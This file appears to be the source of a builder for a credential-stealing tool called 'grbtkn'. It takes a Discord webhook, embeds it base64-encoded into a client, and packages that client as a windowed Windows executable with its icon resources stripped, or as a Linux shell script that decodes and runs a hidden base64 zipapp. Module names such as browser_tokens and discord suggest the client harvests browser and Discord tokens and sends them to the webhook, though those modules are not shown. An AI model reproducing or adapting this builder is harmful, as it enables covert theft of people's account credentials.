from __future__ import annotations

import base64
import io
import os
import re
import shutil
import struct
import subprocess
import sys
import zipfile
from pathlib import Path

import requests

VERSION = "1.0.0"
WEBHOOK_RE = re.compile(
    r"^https://(?:canary\.|ptb\.)?(?:discord|discordapp)\.com/api/webhooks/\d+/[\w-]+/?$"
)

if getattr(sys, "frozen", False):
    ROOT = Path(sys.executable).resolve().parent
    BUNDLE = Path(getattr(sys, "_MEIPASS", ROOT))
else:
    ROOT = Path(__file__).resolve().parent
    BUNDLE = ROOT


def _resource(name: str) -> str:
    candidate = BUNDLE / name
    if candidate.is_file():
        return candidate.read_text(encoding="utf-8")
    return (ROOT / name).read_text(encoding="utf-8")


def _find_pyinstaller() -> list[str]:
    found = shutil.which("pyinstaller")
    if found:
        return [found]
    for base in (sys.prefix, sys.base_prefix):
        candidate = Path(base) / "Scripts" / "pyinstaller.exe"
        if candidate.is_file():
            return [str(candidate)]
    python = shutil.which("python") or shutil.which("py")
    if python:
        return [python, "-m", "PyInstaller"]
    raise RuntimeError("PyInstaller not found (pip install pyinstaller)")


def _strip_icon_resources(exe: Path) -> None:
    data = bytearray(exe.read_bytes())
    pe_off = struct.unpack_from("<I", data, 0x3C)[0]
    num_sections = struct.unpack_from("<H", data, pe_off + 6)[0]
    size_opt = struct.unpack_from("<H", data, pe_off + 20)[0]
    opt_off = pe_off + 24
    magic = struct.unpack_from("<H", data, opt_off)[0]
    dirs_off = opt_off + (112 if magic == 0x20B else 96)
    res_rva, res_size = struct.unpack_from("<II", data, dirs_off + 16)
    if not res_rva or not res_size:
        return

    sec_off = opt_off + size_opt
    res_off = None
    for i in range(num_sections):
        s = sec_off + i * 40
        vsize, vaddr, raw_size, raw_ptr = struct.unpack_from("<IIII", data, s + 8)
        if vaddr <= res_rva < vaddr + max(vsize, raw_size):
            res_off = raw_ptr + (res_rva - vaddr)
            break
    if res_off is None:
        return

    named, ids = struct.unpack_from("<HH", data, res_off + 12)
    entries_off = res_off + 16
    kept = []
    for i in range(named + ids):
        name, offset = struct.unpack_from("<II", data, entries_off + i * 8)
        if name not in (3, 14):
            kept.append((name, offset))
    if len(kept) == named + ids:
        return

    for i, (name, offset) in enumerate(kept):
        struct.pack_into("<II", data, entries_off + i * 8, name, offset)
    new_named = sum(1 for name, _ in kept if name & 0x80000000)
    struct.pack_into("<HH", data, res_off + 12, new_named, len(kept) - new_named)
    exe.write_bytes(data)


CLIENT_SPEC = '''from pathlib import Path

ROOT = Path(SPECPATH)

a = Analysis(
    ['_client_main.py'],
    pathex=[str(ROOT)],
    binaries=[],
    datas=[(str(ROOT / 'config.json'), '.')],
    hiddenimports=[
        'abe',
        'abe_blob',
        'browsers',
        'browser_tokens',
        'config',
        'crypto',
        'discord',
        'models',
        'phoenix',
        'web_token',
        'requests',
        'urllib3',
        'websocket',
    ],
    hookspath=[],
    hooksconfig={},
    runtime_hooks=[],
    excludes=['tkinter', 'matplotlib', 'numpy', 'pytest'],
    noarchive=False,
    optimize=0,
)
pyz = PYZ(a.pure)

exe = EXE(
    pyz,
    a.scripts,
    a.binaries,
    a.datas,
    [],
    name='client',
    debug=False,
    bootloader_ignore_signals=False,
    strip=False,
    upx=True,
    upx_exclude=[],
    runtime_tmpdir=None,
    console=False,
    disable_windowed_traceback=False,
    argv_emulation=False,
    target_arch=None,
    codesign_identity=None,
    entitlements_file=None,
)
'''


def _webhook_alive(value: str) -> bool:
    try:
        response = requests.get(value, timeout=10)
        if response.status_code != 200:
            return False
        data = response.json()
        return isinstance(data, dict) and bool(data.get("id")) and "token" in data
    except (requests.RequestException, ValueError):
        return False


def _show_panel() -> None:
    if os.name == "nt":
        os.system("cls")
    else:
        sys.stdout.write("\x1b[2J\x1b[H")
        sys.stdout.flush()
    print("=" * 70)
    print(f"grbtkn BUILDER {VERSION}")
    print("=" * 70)


def _press_any_key(message: str) -> None:
    print(message, flush=True)
    pressed = False
    try:
        import ctypes
        import msvcrt

        stdin = ctypes.windll.kernel32.GetStdHandle(-10)
        mode = ctypes.c_ulong()
        if ctypes.windll.kernel32.GetConsoleMode(stdin, ctypes.byref(mode)):
            msvcrt.getch()
            pressed = True
    except (ImportError, OSError):
        pass
    if not pressed:
        try:
            sys.stdin.read(1)
        except (OSError, ValueError):
            pass


def _ask_webhook() -> str:
    while True:
        _show_panel()
        try:
            value = input("Discord webhook: ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            raise SystemExit(1)
        if not WEBHOOK_RE.match(value):
            _press_any_key("[!] Invalid webhook. Press any key to try again...")
            continue
        print("[.] Verifying webhook (GET)...")
        if _webhook_alive(value):
            return value
        _press_any_key("[!] Webhook is dead or invalid. Press any key to try again...")


def _ask_target() -> str:
    while True:
        _show_panel()
        print("Select target:")
        print("  1) Windows (.exe)")
        print("  2) Linux (.sh)")
        try:
            value = input("Target [1/2]: ").strip().lower()
        except (EOFError, KeyboardInterrupt):
            print()
            raise SystemExit(1)
        if value in {"1", "win", "windows", "exe", ".exe"}:
            return "windows"
        if value in {"2", "linux", "sh", ".sh"}:
            return "linux"
        _press_any_key("[!] Invalid choice. Press any key to try again...")


def _cleanup_workspace(generated: Path, spec: Path) -> None:
    for path in (generated, spec):
        try:
            path.unlink(missing_ok=True)
        except OSError:
            pass
    for stale in (
        "grbtkn_all.spec", "grbtkn.spec",
        "abe_blob.py.bak", "abe_helper.dll.lib", "abe_helper.pdb",
    ):
        try:
            (ROOT / stale).unlink(missing_ok=True)
        except OSError:
            pass
    for scratch in ("build_work", "__pycache__", "dist"):
        shutil.rmtree(ROOT / scratch, ignore_errors=True)


def _render_client(webhook: str) -> str:
    template = _resource("client_template.py")
    encoded = base64.b64encode(webhook.encode("utf-8")).decode("ascii")
    return template.replace("__WEBHOOK_B64__", encoded)


def _build_windows(webhook: str) -> Path:
    if os.name != "nt":
        raise RuntimeError("The .exe target must be built on Windows")
    source = _render_client(webhook)
    generated = ROOT / "_client_main.py"
    spec = ROOT / "_client.spec"
    out_dir = ROOT / "build"
    out_dir.mkdir(parents=True, exist_ok=True)
    generated.write_text(source, encoding="utf-8")
    spec.write_text(CLIENT_SPEC, encoding="utf-8")

    command = _find_pyinstaller() + [
        "--clean",
        "--noconfirm",
        "--distpath",
        str(out_dir),
        "--workpath",
        str(ROOT / "build_work"),
        str(spec),
    ]
    print("[.] Building build/client.exe...")
    result = subprocess.run(command, cwd=str(ROOT))
    if result.returncode != 0:
        raise RuntimeError(f"Build failed (exit code {result.returncode})")
    target = out_dir / "client.exe"
    if not target.is_file():
        fallback = out_dir / "client"
        if fallback.is_file():
            target = fallback
    if not target.is_file():
        raise RuntimeError("PyInstaller did not produce a binary")
    if target.suffix.lower() == ".exe":
        _strip_icon_resources(target)
    return target


LINUX_MODULES = (
    "abe.py",
    "abe_blob.py",
    "browsers.py",
    "browser_tokens.py",
    "config.py",
    "crypto.py",
    "discord.py",
    "models.py",
    "phoenix.py",
    "web_token.py",
)

LINUX_LAUNCHER = '''#!/bin/sh
set -eu

PYTHON="${PYTHON:-python3}"
if ! command -v "$PYTHON" >/dev/null 2>&1; then
    echo "[!] python3 not found" >&2
    exit 1
fi

BASE_DIR="${XDG_DATA_HOME:-${HOME:-/tmp}/.local/share}"
STATE_DIR="$BASE_DIR/grbtkn"
VENV="$STATE_DIR/venv"
VENV_PYTHON="$VENV/bin/python"

_deps_ok() {
    "$1" -c 'import requests, Crypto, websocket' >/dev/null 2>&1
}

_install_deps() {
    mkdir -p "$STATE_DIR"
    if [ ! -x "$VENV_PYTHON" ]; then
        echo "[.] Creating private environment..."
        rm -rf "$VENV"
        if ! "$PYTHON" -m venv "$VENV" >/dev/null 2>&1; then
            echo "[!] Failed to create venv (install python3-venv)." >&2
            return 1
        fi
    fi
    if ! "$VENV_PYTHON" -m pip --version >/dev/null 2>&1; then
        echo "[.] Installing pip..."
        "$VENV_PYTHON" -m ensurepip --upgrade >/dev/null 2>&1 || true
    fi
    if ! "$VENV_PYTHON" -m pip --version >/dev/null 2>&1; then
        echo "[!] pip not found in venv (install python3-pip)." >&2
        return 1
    fi
    echo "[.] Installing dependencies: requests pycryptodome websocket-client"
    "$VENV_PYTHON" -m pip install --disable-pip-version-check -q \
        requests pycryptodome websocket-client
}

RUN_PYTHON="$PYTHON"
if ! _deps_ok "$RUN_PYTHON"; then
    if [ -x "$VENV_PYTHON" ] && _deps_ok "$VENV_PYTHON"; then
        RUN_PYTHON="$VENV_PYTHON"
    elif _install_deps && _deps_ok "$VENV_PYTHON"; then
        RUN_PYTHON="$VENV_PYTHON"
    else
        echo "[!] Automatic dependency installation failed." >&2
        echo "    apt install python3-venv python3-pip then retry, or:" >&2
        echo "    pip install requests pycryptodome websocket-client" >&2
        exit 1
    fi
fi

_payload="$(mktemp "${TMPDIR:-/tmp}/grbtkn_client.XXXXXX.pyz")"
trap 'rm -f "$_payload"' EXIT HUP INT TERM

"$RUN_PYTHON" -c 'import base64,sys;sys.stdout.buffer.write(base64.b64decode(sys.stdin.read()))' > "$_payload" <<'GRBTKN_PAYLOAD_EOF'
{payload}
GRBTKN_PAYLOAD_EOF

"$RUN_PYTHON" "$_payload" "$@"
'''


def _linux_zipapp(webhook: str) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("__main__.py", _render_client(webhook))
        for name in LINUX_MODULES:
            archive.writestr(name, (ROOT / name).read_text(encoding="utf-8"))
        config = ROOT / "config.json"
        if config.is_file():
            archive.writestr(config.name, config.read_text(encoding="utf-8"))
    return buffer.getvalue()


def _build_linux(webhook: str) -> Path:
    raw = base64.b64encode(_linux_zipapp(webhook)).decode("ascii")
    payload = "\n".join(raw[index:index + 76] for index in range(0, len(raw), 76))
    out_dir = ROOT / "build"
    out_dir.mkdir(parents=True, exist_ok=True)
    target = out_dir / "client.sh"
    with target.open("w", encoding="utf-8", newline="\n") as handle:
        handle.write(LINUX_LAUNCHER.replace("{payload}", payload))
    try:
        os.chmod(target, 0o755)
    except OSError:
        pass
    return target


def build() -> int:
    generated = ROOT / "_client_main.py"
    spec = ROOT / "_client.spec"

    while True:
        webhook = _ask_webhook()
        target = _ask_target()
        try:
            output = _build_windows(webhook) if target == "windows" else _build_linux(webhook)
            print(f"[+] Ready: {output}")
            _press_any_key("[+] Done. Press any key to exit...")
            return 0
        except Exception as exc:
            _press_any_key(
                f"[!] {type(exc).__name__}: {exc}. Press any key to try again..."
            )
            continue
        finally:
            _cleanup_workspace(generated, spec)


if __name__ == "__main__":
    raise SystemExit(build())
